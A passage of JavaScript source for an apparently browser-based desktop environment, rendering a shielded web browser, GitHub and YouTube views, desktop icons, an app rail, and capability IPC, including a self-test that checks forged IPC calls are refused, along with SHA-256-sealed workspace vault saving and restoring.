        img.src = 'https://i.ytimg.com/vi/' + encodeURIComponent(v.id) + '/hqdefault.jpg';
        img.alt = v.title || '';
        card.querySelector('.br-yt-play-badge').textContent = v.duration ? ('▶ ' + v.duration) : '▶ Play';
        card.querySelector('.br-yt-title').textContent = v.title || ('YouTube · ' + v.id);
        card.querySelector('.br-yt-sub').textContent = v.author || 'YouTube';
        card.onclick = () => playVideoInHub(v.id, v.title, v.author, 0);
        grid.appendChild(card);
      }
      if (!vids.length) {
        const empty = document.createElement('p');
        empty.className = 'dim xs-note';
        empty.textContent = c.activeCat === 'history' ? 'No watch history yet — click any video or paste a YouTube URL above.'
          : c.activeCat === 'saved' ? 'No saved videos yet — click "☆ Save" while watching a video.'
          : 'No videos found for this query. Try another keyword, paste a YouTube URL, or add an optional YouTube API key.';
        page.appendChild(empty);
      } else {
        page.appendChild(grid);
      }
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'github_repo') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const hd = document.createElement('div');
      hd.className = 'br-gh-head';
      const m = c.meta || {};
      hd.innerHTML =
        '<div class="br-gh-title"><b>🐙 ' + c.owner + '/' + c.repo + (c.subPath ? (' / ' + c.subPath) : '') + '</b><div class="wasm-foot-btns">' +
          (c.subPath ? '<button type="button" class="xs" id="br-gh-up">↑ Up</button>' : '') +
          '<a class="xs" target="_blank" rel="noopener noreferrer" id="br-gh-ext">↗ Open on GitHub</a>' +
        '</div></div>' +
        '<div class="dim xs-note"></div>' +
        '<div class="br-gh-stats"></div>';
      hd.querySelector('#br-gh-ext').href = c.url;
      if (c.subPath && hd.querySelector('#br-gh-up')) {
        const upPath = c.subPath.split('/').slice(0, -1).join('/');
        hd.querySelector('#br-gh-up').onclick = () => navigateBrowserTab(tab, upPath ? ('https://github.com/' + c.owner + '/' + c.repo + '/tree/' + c.branch + '/' + upPath) : ('https://github.com/' + c.owner + '/' + c.repo), true, 'shield');
      }
      hd.querySelector('.xs-note').textContent = m.description || (c.meta ? 'Repository files & README via GitHub API (zero scripts)' : 'Private repository or API rate-limited — click "↗ Open on GitHub" to view signed in.');
      hd.querySelector('.br-gh-stats').textContent = c.meta
        ? ('★ ' + (m.stargazers_count || 0) + ' stars · ⑂ ' + (m.forks_count || 0) + ' forks · ' + (m.language || 'Code') + ' · branch: ' + c.branch)
        : 'Public GitHub API returned 404/403 (private repo or unauthenticated limit)';
      page.appendChild(hd);

      if (c.entries && c.entries.length) {
        const tree = document.createElement('div');
        tree.className = 'br-gh-tree';
        for (const e of c.entries.slice(0, 60)) {
          const row = document.createElement('button');
          row.type = 'button'; row.className = 'br-gh-row';
          const left = document.createElement('span');
          left.textContent = (e.type === 'dir' ? '📁 ' : '📄 ') + e.name;
          const right = document.createElement('span');
          right.className = 'dim';
          right.textContent = e.type === 'dir' ? 'dir' : ((e.size || 0) + ' B');
          row.append(left, right);
          row.onclick = () => {
            const kindSeg = e.type === 'dir' ? 'tree' : 'blob';
            navigateBrowserTab(tab, 'https://github.com/' + c.owner + '/' + c.repo + '/' + kindSeg + '/' + c.branch + '/' + e.path, true, 'shield');
          };
          tree.appendChild(row);
        }
        page.appendChild(tree);
      }
      if (c.readme) {
        const art = document.createElement('article');
        art.className = 'br-article';
        art.replaceChildren(renderSafeMarkdown(c.readme, {
          baseRawUrl: 'https://raw.githubusercontent.com/' + c.owner + '/' + c.repo + '/' + c.branch + '/',
          baseLinkUrl: 'https://github.com/' + c.owner + '/' + c.repo + '/blob/' + c.branch + '/',
          onLink: href => navigateBrowserTab(tab, href, true),
        }));
        page.appendChild(art);
      }
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'github_file') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const strip = document.createElement('div');
      strip.className = 'br-meta-strip';
      strip.innerHTML = '<span></span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-gh-back">← Repo Root</button><a class="xs" id="br-gh-fext" target="_blank" rel="noopener noreferrer">↗ GitHub</a></div>';
      strip.querySelector('span').textContent = '🐙 ' + c.owner + '/' + c.repo + ' · ' + c.path + ' (' + c.code.length + ' B)';
      strip.querySelector('#br-gh-back').onclick = () => navigateBrowserTab(tab, 'https://github.com/' + c.owner + '/' + c.repo, true, 'shield');
      strip.querySelector('#br-gh-fext').href = c.url;
      const pre = document.createElement('pre');
      pre.className = 'br-gh-code';
      pre.textContent = c.code;
      page.append(strip, pre);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'search' || c.kind === 'feed') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const head = document.createElement('div');
      head.className = 'br-meta-strip';
      if (c.kind === 'search') {
        head.innerHTML = '<span></span><div class="br-search-ext"><button type="button" class="primary xs" id="br-in-yt">▶ Search in YouTube Hub</button><a class="xs" id="br-ext-gg" target="_blank" rel="noopener noreferrer">🔍 Google ↗</a><a class="xs" id="br-ext-ddg" target="_blank" rel="noopener noreferrer">🦆 DuckDuckGo ↗</a></div>';
        head.querySelector('span').textContent = '🔍 "' + c.query + '" · ' + c.items.length + ' results · 0 scripts';
        head.querySelector('#br-in-yt').onclick = () => navigateBrowserTab(tab, 'https://www.youtube.com/results?search_query=' + encodeURIComponent(c.query), true, 'shield');
        head.querySelector('#br-ext-gg').href = 'https://www.google.com/search?q=' + encodeURIComponent(c.query);
        head.querySelector('#br-ext-ddg').href = 'https://duckduckgo.com/?q=' + encodeURIComponent(c.query);
      } else {
        head.textContent = '📰 ' + c.heading + ' · ' + c.items.length + ' items · 0 scripts';
      }
      page.appendChild(head);
      const list = document.createElement('div');
      list.className = 'br-link-list';
      for (const item of c.items) {
        const row = document.createElement('button');
        row.type = 'button'; row.className = 'br-sr-card';
        row.innerHTML = '<div class="br-sr-top"><span class="br-badge"></span><span class="br-sr-dom"></span><span class="br-sr-score"></span></div><div class="br-sr-title"></div><div class="br-sr-snip"></div>';
        const bd = row.querySelector('.br-badge');
        if (item.badge) bd.classList.add(item.badge);
        bd.textContent = item.tag || 'WEB';
        row.querySelector('.br-sr-dom').textContent = item.domain || item.url;
        if (typeof item.score === 'number') row.querySelector('.br-sr-score').textContent = 'BM25 ' + item.score.toFixed(1);
        row.querySelector('.br-sr-title').textContent = item.title;
        if (c.kind === 'search') renderHighlightedSnippet(row.querySelector('.br-sr-snip'), item.desc || '', c.query);
        else row.querySelector('.br-sr-snip').textContent = item.desc || '';
        row.onclick = () => {
          if (item.extOnly) { window.open(item.url, '_blank', 'noopener,noreferrer'); return; }
          navigateBrowserTab(tab, item.url, true, item.mode || '');
        };
        list.appendChild(row);
      }
      if (!c.items.length) {
        const p = document.createElement('p'); p.className = 'dim'; p.textContent = 'No instant results found. Use the Google / YouTube buttons above.';
        list.appendChild(p);
      }
      page.appendChild(list);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'reader') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const st = c.stats || {};
      const strip = document.createElement('div');
      strip.className = 'br-meta-strip';
      strip.innerHTML = '<span></span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-rd-live">🌐 Try Live View</button><a class="xs" id="br-rd-ext" target="_blank" rel="noopener noreferrer">↗ Host Tab</a></div>';
      strip.querySelector('span').textContent = '🛡 Wasm Shield Verified · ' + (st.scriptsStripped || 0) + ' scripts · ' + (st.embedsStripped || 0) + ' embeds · ' + (st.handlersStripped || 0) + ' handlers stripped · ' + (st.execUs || 1) + ' us';
      strip.querySelector('#br-rd-live').onclick = () => navigateBrowserTab(tab, c.url, false, 'live');
      const ea = strip.querySelector('#br-rd-ext');
      if (/^https?:/i.test(c.url)) ea.href = c.url; else ea.hidden = true;
      const art = document.createElement('article');
      art.className = 'br-article';
      art.replaceChildren(renderSafeMarkdown((c.title ? '# ' + c.title + '\n\n' : '') + (c.text || '(empty)'), {
        baseLinkUrl: /^https?:/i.test(c.url) ? c.url : '',
        onLink: href => navigateBrowserTab(tab, href, true),
      }));
      page.append(strip, art);
      view.replaceChildren(page);
      return;
    }

    const page = document.createElement('div');
    page.className = 'br-page';
    const box = document.createElement('div');
    box.className = 'hub-box';
    box.innerHTML = '<h3></h3><p class="dim xs-note"></p><div class="wasm-foot-btns"><button type="button" class="primary xs" id="br-fb-live">🌐 Open in Sandboxed Live Frame</button><a class="xs" id="br-fb-ext" target="_blank" rel="noopener noreferrer">↗ Open in Host Browser Tab</a><button type="button" class="ghost xs" id="br-fb-home">⌂ Start Page</button></div>';
    box.querySelector('h3').textContent = c.kind === 'cors_fallback' ? 'Cross-Origin Fetch Restricted by Target Server' : (c.title || 'Page Load Notice');
    box.querySelector('p').textContent = c.kind === 'cors_fallback'
      ? ('Target site (' + c.url + ') blocks direct static-browser CORS reading (' + c.reason + '). You can still open it in Sandboxed Live Frame or a new host tab.')
      : (c.message || 'Unable to load page.');
    const liveB = box.querySelector('#br-fb-live');
    if (c.kind === 'cors_fallback') liveB.onclick = () => navigateBrowserTab(tab, c.url, false, 'live');
    else liveB.hidden = true;
    const extA = box.querySelector('#br-fb-ext');
    const extUrl = c.url || c.fallbackUrl || '';
    if (/^https?:/i.test(extUrl)) extA.href = extUrl; else extA.hidden = true;
    box.querySelector('#br-fb-home').onclick = () => navigateBrowserTab(tab, 'jot://home', true);
    page.appendChild(box);
    view.replaceChildren(page);
  }

  function openBrowserWindow(initialUrl = 'jot://home') {
    const win = createOrFocusWindow({ id: 'browser', appId: 'browser', kind: 'native', title: 'jot Browser · Wasm Shield', icon: '🌐', w: 920, h: 610, x: 110, y: 20 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="br-shell">' +
          '<div id="br-tabbar" class="br-tabbar"></div>' +
          '<div class="br-nav">' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-back" title="Back">' + icUi('arrow-left', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-fwd" title="Forward">' + icUi('arrow-right', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-reload" title="Reload">' + icUi('refresh', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-home" title="Start Page">' + icUi('home', 13) + '</button>' +
            '<form id="br-addr-form" class="br-addr-form"><input id="br-url" class="br-addr" type="text" autocomplete="off" spellcheck="false" placeholder="https://… , jot://home , or search…"></form>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-bm-add" title="Toggle Bookmark">' + icUi('star', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn on" id="br-mode-shield" title="Fast Wasm-Shielded Reader">' + icUi('shield-ok', 13) + '<span>Shield</span></button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-mode-live" title="Sandboxed Live Frame">' + icUi('globe', 13) + '<span>Live</span></button>' +
            '<button type="button" class="br-shield-pill ic-btn" id="br-shield-pill" title="Open Wasm Shield Lab">' + icUi('shield-ok', 12) + '<span>Verified</span></button>' +
          '</div>' +
          '<div id="br-bmarks" class="br-bmarks"></div>' +
          '<div id="br-view" class="br-view"></div>' +
        '</div>';

      win.bodyEl.querySelector('#br-addr-form').onsubmit = ev => {
        ev.preventDefault();
        const t = activeBrowserTab() || createBrowserTab('jot://home');
        navigateBrowserTab(t, $('br-url').value, true);
      };
      win.bodyEl.querySelector('#br-back').onclick = () => {
        const t = activeBrowserTab();
        if (t && t.histIdx > 0) { t.histIdx--; navigateBrowserTab(t, t.history[t.histIdx], false); }
      };
      win.bodyEl.querySelector('#br-fwd').onclick = () => {
        const t = activeBrowserTab();
        if (t && t.histIdx < t.history.length - 1) { t.histIdx++; navigateBrowserTab(t, t.history[t.histIdx], false); }
      };
      win.bodyEl.querySelector('#br-reload').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false);
      };
      win.bodyEl.querySelector('#br-home').onclick = () => {
        const t = activeBrowserTab() || createBrowserTab('jot://home');
        navigateBrowserTab(t, 'jot://home', true);
      };
      win.bodyEl.querySelector('#br-mode-shield').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false, 'shield');
      };
      win.bodyEl.querySelector('#br-mode-live').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false, 'live');
      };
      win.bodyEl.querySelector('#br-shield-pill').onclick = () => {
        const t = activeBrowserTab() || createBrowserTab('jot://shield');
        navigateBrowserTab(t, 'jot://shield', true);
      };
      win.bodyEl.querySelector('#br-bm-add').onclick = () => {
        const t = activeBrowserTab();
        if (!t) return;
        const idx = browserBookmarks.findIndex(b => b.url === t.url);
        if (idx >= 0) { browserBookmarks.splice(idx, 1); notify('Removed bookmark', ''); }
        else { browserBookmarks.push({ title: (t.title || t.url).slice(0, 22), url: t.url, mode: t.mode }); notify('★ Bookmarked ' + t.title, 'ok'); }
        renderBrowserChrome();
        if (lastVaultInfo.verified) saveVault(true).catch(() => {});
      };
    }
    if (!browserTabs.length) {
      const t = createBrowserTab(initialUrl);
      navigateBrowserTab(t, initialUrl, true);
    } else if (initialUrl && initialUrl !== 'jot://home') {
      const t = createBrowserTab(initialUrl);
      navigateBrowserTab(t, initialUrl, true);
    } else {
      renderBrowserWindow();
    }
    return win;
  }

  // ---- Command Rail, Bottom Status Strip, Volume Popover & Quick Command Palette -------------------------------
  function allDesktopItems() {
    const items = [
      ...NATIVE_APPS.map(a => ({ id: a.id, label: a.label, icon: a.icon, desc: a.desc })),
      ...WASM_BUILTIN.map(a => ({ id: a.id, label: a.label, icon: a.icon, desc: a.desc })),
    ];
    for (const a of appLibrary.values()) {
      if (!a.builtin) items.push({ id: a.id, label: a.label, icon: a.icon || '✦', desc: 'Verified custom app' });
    }
    return items;
  }

  // Pinned core apps stay uncluttered at top; system utilities (Monitor/Devices/Settings) live in bottom tray & pinned rail footer
  const RAIL_SYSTEM_IDS = new Set(['monitor', 'devices', 'settings']);
  function railItems() {
    const core = NATIVE_APPS
      .filter(a => !RAIL_SYSTEM_IDS.has(a.id))
      .map(a => ({ id: a.id, label: a.label, icon: a.icon, desc: a.desc, group: 'core' }));
    const apps = [];
    for (const b of WASM_BUILTIN) {
      if (installedPkgIds.has(b.id)) apps.push({ id: b.id, label: b.label, icon: b.icon, desc: b.desc, group: 'apps' });
    }
    for (const a of appLibrary.values()) {
      if (!a.builtin) apps.push({ id: a.id, label: a.label, icon: a.icon || '✦', desc: 'Verified custom app', group: 'apps' });
    }
    return { core, apps };
  }

  // Desktop Wallpaper shows ONLY user-created folders & files (/home/Desktop + top-level user folders)
  function renderDesktopIcons() {
    const el = $('os-desk-icons');
    if (!el) return;
    const entries = [];
    // User workspace folders in /home (excluding /home/Desktop itself)
    const homeListed = vfsList('/home');
    for (const d of homeListed.dirs) {
      if (d === 'Desktop') continue;
      entries.push({ kind: 'dir', name: d, path: '/home/' + d });
    }
    // User folders & files placed directly on /home/Desktop
    const deskListed = vfsList('/home/Desktop');
    for (const d of deskListed.dirs) entries.push({ kind: 'dir', name: d, path: '/home/Desktop/' + d });
    for (const f of deskListed.files) entries.push({ kind: 'file', name: f.name, path: f.path, bytes: f.bytes });
    // Also any files placed directly in /home root
    for (const f of homeListed.files) entries.push({ kind: 'file', name: f.name, path: f.path, bytes: f.bytes });

    const validPaths = new Set(entries.map(e => e.path));
    for (const p of Array.from(deskSelectedPaths)) if (!validPaths.has(p)) deskSelectedPaths.delete(p);

    el.replaceChildren(...entries.map(item => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'desk-icon' + (deskSelectedPaths.has(item.path) ? ' sel' : '');
      b.dataset.path = item.path;
      b.dataset.kind = item.kind;
      b.title = item.path + (item.kind === 'dir' ? ' (Double-click to open folder)' : ' (' + item.bytes + ' B · Double-click to open)');
      const ic = item.kind === 'dir'
        ? icApp('files', 36)
        : '<div class="desk-file-tile">' + icFile(item.name, 22) + '</div>';
      b.innerHTML = ic + '<span class="desk-icon-lbl"></span>';
      b.querySelector('.desk-icon-lbl').textContent = item.name;
      b.onclick = ev => {
        ev.stopPropagation();
        if (ev.ctrlKey || ev.metaKey || ev.shiftKey) {
          if (deskSelectedPaths.has(item.path)) deskSelectedPaths.delete(item.path);
          else deskSelectedPaths.add(item.path);
        } else {
          deskSelectedPaths.clear();
          deskSelectedPaths.add(item.path);
        }
        el.querySelectorAll('.desk-icon').forEach(n => n.classList.toggle('sel', deskSelectedPaths.has(n.dataset.path)));
      };
      b.ondblclick = ev => {
        ev.stopPropagation();
        if (item.kind === 'dir') { vfsCwd = item.path; filesSelectedPath = ''; filesSelectedSet.clear(); openFilesWindow(); }
        else openNotesWindow(item.path);
      };
      b.oncontextmenu = ev => {
        ev.preventDefault(); ev.stopPropagation();
        if (!deskSelectedPaths.has(item.path)) {
          deskSelectedPaths.clear();
          deskSelectedPaths.add(item.path);
          el.querySelectorAll('.desk-icon').forEach(n => n.classList.toggle('sel', deskSelectedPaths.has(n.dataset.path)));
        }
        if (deskSelectedPaths.size > 1) {
          const selItems = entries.filter(e => deskSelectedPaths.has(e.path));
          const selFiles = selItems.filter(e => e.kind === 'file');
          const menu = [];
          menu.push({
            uiIcon: 'edit',
            label: 'Open Selected (' + selItems.length + ')',
            action: () => {
              for (const it of selItems) {
                if (it.kind === 'dir') { vfsCwd = it.path; openFilesWindow(); }
                else openNotesWindow(it.path);
              }
            },
          });
          if (selFiles.length) {
            menu.push({
              uiIcon: 'upload',
              label: 'Download ' + selFiles.length + ' File(s)',
              action: () => {
                for (const it of selFiles) { if (sys()) sys().downloadLocalFile(it.name, vfsRead(it.path) || ''); }
                notify('Downloaded ' + selFiles.length + ' file(s)', 'ok');
              },
            });
            menu.push({ sep: true }, {
              uiIcon: 'trash',
              label: 'Delete ' + selFiles.length + ' File(s)',
              danger: true,
              action: () => {
                for (const it of selFiles) vfsDelete(it.path);
                deskSelectedPaths.clear();
                saveVault(true);
                notify('Deleted ' + selFiles.length + ' file(s)', 'ok');
              },
            });
          }
          showContextMenu(ev.clientX, ev.clientY, menu);
          return;
        }
        if (item.kind === 'dir') {
          showContextMenu(ev.clientX, ev.clientY, [
            { uiIcon: 'folder', label: 'Open in Files', action: () => { vfsCwd = item.path; openFilesWindow(); } },
          ]);
        } else {
          const items = [{ uiIcon: 'edit', label: 'Open in Editor', action: () => openNotesWindow(item.path) }];
          if (item.name.toLowerCase().endsWith('.jots')) items.push({ uiIcon: 'play', label: 'Verify & Run', action: () => runJotsFromPath(item.path) });
          items.push({ uiIcon: 'upload', label: 'Download to PC', action: () => { if (sys()) sys().downloadLocalFile(item.name, vfsRead(item.path) || ''); } });
          items.push({ sep: true }, { uiIcon: 'trash', label: 'Delete', danger: true, action: () => { vfsDelete(item.path); deskSelectedPaths.delete(item.path); saveVault(true); } });
          showContextMenu(ev.clientX, ev.clientY, items);
        }
      };
      return b;
    }));
  }

  const RAIL_SHORT = {
    browser: 'Browser', files: 'Files', notes: 'Editor', terminal: 'Terminal', ai: 'AI',
    packages: 'Apps', monitor: 'Monitor', devices: 'Devices', settings: 'Settings',
    starfighter: 'Starfight', music: 'Music', breakout: 'Breakout', synth: 'Synth', calc: 'Calc',
  };
  const RAIL_SHORT_JA = {
    browser: 'ブラウザ', files: 'ファイル', notes: 'エディタ', terminal: '端末', ai: 'AI',
    packages: 'アプリ', monitor: 'モニター', devices: 'デバイス', settings: '設定',
    starfighter: 'Starfight', music: '音楽', breakout: 'Breakout', synth: 'シンセ', calc: '電卓',
  };

  function renderRail() {
    const el = $('os-rail');
    if (!el) return;
    const runningIds = new Set(Array.from(windows.values()).map(w => w.appId));
    const labels = osSettings.lang === 'ja' ? RAIL_SHORT_JA : RAIL_SHORT;
    const { core, apps } = railItems();
    const mkBtn = item => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'rail-btn' + (runningIds.has(item.id) ? ' running' : '') + (recentlyInstalledId === item.id ? ' just-installed' : '');
      b.title = item.label + ' — ' + item.desc;
      b.innerHTML = '<span class="rail-glyph">' + icApp(item.id, 26) + '</span><span class="rail-lbl"></span>';
      b.querySelector('.rail-lbl').textContent = labels[item.id] || item.label.split(' ')[0];
      b.onclick = () => openApp(item.id);
      return b;
    };
    const nodes = core.map(mkBtn);
    if (apps.length) {
      const sep = document.createElement('hr');
      sep.className = 'rail-sep';
      nodes.push(sep, ...apps.map(mkBtn));
    }
    el.replaceChildren(...nodes);

    // Dedicated bottom-pinned Settings button in rail footer + system tray highlight
    const rsBtn = $('rail-settings-btn');
    const rsIc = $('rail-settings-ic');
    const rsLbl = $('rail-settings-lbl');
    if (rsIc && !rsIc.dataset.ready) {
      rsIc.dataset.ready = '1';
      rsIc.innerHTML = icApp('settings', 24);
    }
    if (rsLbl) rsLbl.textContent = labels.settings || 'Settings';
    if (rsBtn) {
      rsBtn.classList.toggle('running', runningIds.has('settings'));
      rsBtn.title = tr('settingsTitle');
    }
    const barSet = $('os-bar-settings');
    if (barSet) {
      barSet.classList.toggle('active-pill', runningIds.has('settings'));
      barSet.title = tr('settingsTitle');
    }
    renderDesktopIcons();
  }

  function renderTaskStrip() {
    const el = $('os-task-chips');
    if (!el) return;
    el.replaceChildren(...Array.from(windows.values()).map(w => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'task-chip' + (w.id === focusedWinId && !w.minimized ? ' on' : '') + (w.minimized ? ' min' : '');
      b.innerHTML = icApp(w.appId || w.id, 15) + '<span></span>';
      b.querySelector('span').textContent = w.title;
      b.onclick = () => {
        if (w.minimized) { w.minimized = false; w.el.hidden = false; focusWindow(w.id); }
        else if (w.id === focusedWinId) minimizeWindow(w.id);
        else focusWindow(w.id);
      };
      b.oncontextmenu = ev => {
        ev.preventDefault(); ev.stopPropagation();
        showContextMenu(ev.clientX, ev.clientY, [
          { uiIcon: 'grid', label: 'Snap Left', action: () => snapWindow(w.id, 'left') },
          { uiIcon: 'grid', label: 'Snap Right', action: () => snapWindow(w.id, 'right') },
          { uiIcon: 'close', label: 'Close', danger: true, action: () => closeWindow(w.id) },
        ]);
      };
      return b;
    }));
  }

  function renderVolumeUi() {
    if (!sys()) return;
    const a = sys().getAudioState();
    const btn = $('os-bar-sound');
    if (btn) {
      const key = (a.muted ? 'M' : 'U') + ':' + a.volume;
      if (btn.dataset.lastKey !== key) {
        btn.dataset.lastKey = key;
        btn.innerHTML = icUi(a.muted ? 'volume-mute' : 'volume-on', 13) + '<span>' + (a.muted ? 'Muted' : a.volume + '%') + '</span>';
        btn.classList.toggle('active-pill', !a.muted);
      }
    }
    const vp = $('os-vol-pop');
    if (vp && !vp.hidden) {
      if ($('vol-range') && $('vol-range').value !== String(a.volume)) $('vol-range').value = String(a.volume);
      if ($('vol-pct')) $('vol-pct').textContent = a.muted ? 'Muted' : a.volume + '%';
      if ($('vol-mute-btn')) $('vol-mute-btn').textContent = a.muted ? 'Unmute' : 'Mute';
      if ($('vol-vu-fill')) $('vol-vu-fill').style.width = a.peak + '%';
      const sinkSel = $('vol-sink');
      if (sinkSel && Array.isArray(a.outputs) && a.outputs.length && sinkSel.options.length !== a.outputs.length) {
        sinkSel.replaceChildren(...a.outputs.map(o => Object.assign(document.createElement('option'), { value: o.deviceId, textContent: o.label })));
        sinkSel.value = a.sinkId || '';
        sinkSel.disabled = !a.sinkSupported;
      }
    }
  }

  function renderStatusBarPills() {
    const vb = $('os-bar-vault');
    if (vb) {
      const vKey = (lastVaultInfo.verified ? 'V:' + lastVaultInfo.sha256.slice(0, 8) : 'S');
      if (vb.dataset.lastKey !== vKey) {
        vb.dataset.lastKey = vKey;
        vb.innerHTML = icUi('lock', 12) + '<span>' + (lastVaultInfo.verified ? lastVaultInfo.sha256.slice(0, 8) : 'Save') + '</span>';
        vb.classList.toggle('active-pill', lastVaultInfo.verified);
      }
    }
    const aiPill = $('os-bar-ai');
    if (aiPill) {
      const avail = lastAiScan.discovered.filter(d => d.available && d.provider !== 'browser').length;
      const lbl = activeAiChoice.model ? activeAiChoice.model.replace(/^cli:/, '') : (avail ? (avail + ' AI') : 'AI Hub');
      const aKey = (activeAiChoice.model ? '1:' : '0:') + lbl;
      if (aiPill.dataset.lastKey !== aKey) {
        aiPill.dataset.lastKey = aKey;
        aiPill.innerHTML = icUi('sparkles', 12) + '<span>' + lbl + '</span>';
        aiPill.classList.toggle('active-pill', !!activeAiChoice.model);
      }
    }
  }

  function toggleSpotlight(force) {
    const ov = $('os-spotlight');
    if (!ov) return;
    const show = typeof force === 'boolean' ? force : ov.hidden;
    ov.hidden = !show;
    if (show) { const inp = $('os-spot-in'); inp.value = ''; renderSpotlight(''); setTimeout(() => inp.focus(), 10); }
  }

  function renderSpotlight(q) {
    const list = $('os-spot-list');
    if (!list) return;
    const query = String(q || '').trim().toLowerCase();
    const matches = allDesktopItems().filter(i => !query || i.label.toLowerCase().includes(query) || i.desc.toLowerCase().includes(query));
    list.replaceChildren(...matches.map(item => {
      const b = document.createElement('button');
      b.type = 'button'; b.className = 'spot-row';
      b.innerHTML = '<span class="ic-btn">' + icApp(item.id, 20) + '<b></b></span><span class="dim"></span>';
      b.querySelector('b').textContent = item.label;
      b.querySelector('.dim').textContent = item.desc;
      b.onclick = () => { toggleSpotlight(false); openApp(item.id); };
      return b;
    }));
  }

  // ---- Capability IPC, Vault & System 2 AI Operations ----------------------------------------------------------
  function grantIpcRoute(ep, src, dst) {
    if (!dk) return 0n;
    const tok = dk.call(DCMD.IPC_GRANT, ep, src, dst);
    ipcRoutes[ep] = { ep, active: tok !== 0n, src, dst, token: tok, lastVal: 0n, count: 0 };
    notify('Capability IPC linked ep' + ep + ': Slot ' + src + ' → Slot ' + dst, 'ok');
    renderMonitorWindow();
    return tok;
  }

  function revokeIpcRoute(ep) {
    if (!dk) return 0n;
    const cnt = dk.call(DCMD.IPC_REVOKE, ep, 0, 0);
    ipcRoutes[ep].active = false; ipcRoutes[ep].token = 0n;
    notify('Capability IPC revoked ep' + ep, '');
    renderMonitorWindow();
    return cnt;
  }

  function testForgedIpc(ep = 0) {
    if (!dk) return { refused: false };
    const route = ipcRoutes[ep];
    const attacker = (route.src + 2) & 3;
    const before = dk.num(DW.ipcRefused);
    const ret = dk.call(DCMD.IPC_FORGE, ep, attacker, route.token || 99n);
    const after = dk.num(DW.ipcRefused), pmm = dk.num(DW.pmmInUse);
    const refused = ret === 0n && after > before && pmm === 0;
    notify(refused ? '🛡 SECURITY PASS: Forged IPC blocked (0 memory leaked)' : 'Forge unexpected', refused ? 'ok' : 'bad');
    renderMonitorWindow();
    return { refused, ret: Number(ret), refusedCount: after, pmmInUse: pmm };
  }

  function buildVaultPayload() {
    const savedApps = [];
    for (const a of appLibrary.values()) {
      if (!a.builtin) savedApps.push({ id: a.id, label: a.label, icon: a.icon, unit: a.unit, source: a.source, abiVer: a.abiVer, certDigest: a.certDigest, wcet: a.wcet });
    }
    const brain = window.jotAiBridge && window.jotAiBridge.exportBrainVault ? window.jotAiBridge.exportBrainVault() : null;
    const opt = window.jotOpt && window.jotOpt.exportVaultState ? window.jotOpt.exportVaultState() : null;
    return {
      schema: 'jot.os.vault/1', savedAt: Date.now(), theme: currentTheme, settings: { ...osSettings }, focusedSlot, activeAiChoice,
      installedPackages: Array.from(installedPkgIds), browserBookmarks, ytHistory, ytSaved, vfs,
      slots: slots.map(s => ({ idx: s.idx, state: s.state, prio: s.prio, budgetUs: s.budgetUs, appId: s.appId })),
      ipcRoutes: ipcRoutes.map(r => ({ ep: r.ep, active: r.active, src: r.src, dst: r.dst })),
      savedApps, brain, opt,
    };
  }

  async function saveVault(quiet = false) {
    if (!dk) return { ok: false, reason: 'not ready' };
    const obj = buildVaultPayload();
    const payloadStr = JSON.stringify(obj), bytes = enc.encode(payloadStr);
    if (bytes.length > 131072) { notify('Vault exceeds 128 KiB', 'bad'); return { ok: false, reason: 'too large' }; }
    const n = dk.writeVaultPayload(bytes);
    dk.call(DCMD.VAULT_SEAL, n, 0, 0);
    const sha256 = dk.readSha256Hex();
    await storagePutVault({ payload: payloadStr, sha256 });
    lastVaultInfo = { verified: true, sha256, savedAt: obj.savedAt, apps: obj.savedApps.length, elites: (obj.brain ? obj.brain.elites.length : 0) + (obj.opt ? obj.opt.archive.length : 0) };
    if (!quiet) notify('🔒 Workspace sealed (SHA-256 ' + sha256.slice(0, 12) + '…)', 'ok');
    renderStatusBarPills();
    renderMonitorWindow();
    return { ok: true, sha256, bytes: n, apps: obj.savedApps.length, elites: lastVaultInfo.elites };
  }

  async function restoreVault(quiet = false) {
    if (!dk) return { ok: false, reason: 'not ready' };
    const rec = await storageGetVault();
    if (!rec) return { ok: false, reason: 'empty' };
    const bytes = enc.encode(rec.payload);
    if (bytes.length > 131072 || !dk.writeSha256Hex(rec.sha256)) return { ok: false, reason: 'malformed' };
    const n = dk.writeVaultPayload(bytes);
    if (dk.call(DCMD.VAULT_VERIFY, n, 0, 0) !== 1n) {
      lastVaultInfo.verified = false;
      notify('🛡 Tampered Vault REJECTED by SHA-256!', 'bad');
      renderMonitorWindow();
      return { ok: false, reason: 'tamper_rejected' };
    }
    const obj = JSON.parse(rec.payload);
    if (obj.schema !== 'jot.os.vault/1') return { ok: false, reason: 'bad_schema' };
    if (obj.settings && typeof obj.settings === 'object') {
      osSettings = { ...DEFAULT_OS_SETTINGS(), ...obj.settings };
      applyOsSettings(false);
    } else if (obj.theme) {
      setTheme(obj.theme);
    }
    if (obj.activeAiChoice && typeof obj.activeAiChoice === 'object') activeAiChoice = { provider: 'ollama', model: '', submodel: '', effort: '', ...obj.activeAiChoice };
    if (Array.isArray(obj.installedPackages)) installedPkgIds = new Set(obj.installedPackages);
    if (Array.isArray(obj.browserBookmarks) && obj.browserBookmarks.length) browserBookmarks = obj.browserBookmarks;
